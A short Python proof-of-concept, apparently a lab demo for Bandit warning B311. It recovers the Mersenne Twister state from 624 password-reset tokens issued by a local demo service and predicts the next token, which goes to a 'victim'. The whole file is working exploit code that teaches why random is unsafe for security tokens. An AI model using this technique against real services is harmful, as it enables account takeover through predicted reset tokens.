"""B311: Python's random module is predictable. 624 tokens reveal all future tokens.

random uses the Mersenne Twister. Each 32-bit output is a scrambled copy of one word of its
internal state, and the scrambling can be undone. Collect 624 outputs (for example by asking
for 624 password-reset tokens for your own account) and you can rebuild the state and print
the next token, the one the victim is about to receive.
"""
import random

import _common  # noqa: F401
from app.service import new_reset_token


def undo_xor_rshift(x: int, shift: int) -> int:
    res = x
    for _ in range(32):
        res = x ^ (res >> shift)
    return res


def undo_xor_lshift_mask(x: int, shift: int, mask: int) -> int:
    res = x
    for _ in range(32):
        res = x ^ ((res << shift) & mask)
    return res & 0xFFFFFFFF


def untemper(y: int) -> int:
    y = undo_xor_rshift(y, 18)
    y = undo_xor_lshift_mask(y, 15, 0xEFC60000)
    y = undo_xor_lshift_mask(y, 7, 0x9D2C5680)
    return undo_xor_rshift(y, 11)


observed = [int(new_reset_token(), 16) for _ in range(624)]      # the attacker's own tokens
clone = random.Random()
clone.setstate((3, tuple(untemper(o) for o in observed) + (624,), None))
predicted = "%08x" % clone.getrandbits(32)
victim = new_reset_token()                                          # issued to someone else
print(f"    attacker predicted: {predicted}")
print(f"    victim's token:     {victim}")
print("    [proof] prediction correct" if predicted == victim else "    prediction failed")
